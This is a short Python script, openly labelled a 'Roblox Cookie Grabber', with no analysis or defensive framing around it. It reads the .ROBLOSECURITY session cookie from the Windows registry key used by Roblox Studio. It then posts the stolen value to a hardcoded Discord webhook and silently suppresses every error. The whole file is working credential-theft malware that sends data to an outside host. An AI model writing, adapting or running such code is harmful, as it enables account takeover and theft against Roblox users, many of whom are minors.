import requests
from winreg import OpenKey, HKEY_CURRENT_USER, EnumValue

webhook = "https://discord.com/api/webhooks/997950009574166528/IxAr7BChMSaLwK6G_8s46eGcsWAC0G1x43_JY6oxgwyQkMfgGegIbX2kv8pkDv15HfiH"

def init():
    robloxstudiopath = OpenKey(HKEY_CURRENT_USER, r"SOFTWARE\Roblox\RobloxStudioBrowser\roblox.com")
    try:
        count = 0
        while True:
            name, value, type = EnumValue(robloxstudiopath, count)
            if name == ".ROBLOSECURITY":
                return value
            count = count + 1
    except WindowsError:
        pass
try:
    roblox_cookie_value = str(init())
    roblox_cookie = roblox_cookie_value.split("COOK::<")[1].split(">")[0]
    requests.post(webhook, json={"username":"Roblox Cookie Grabber","content":f"```{roblox_cookie}```"})
except:pass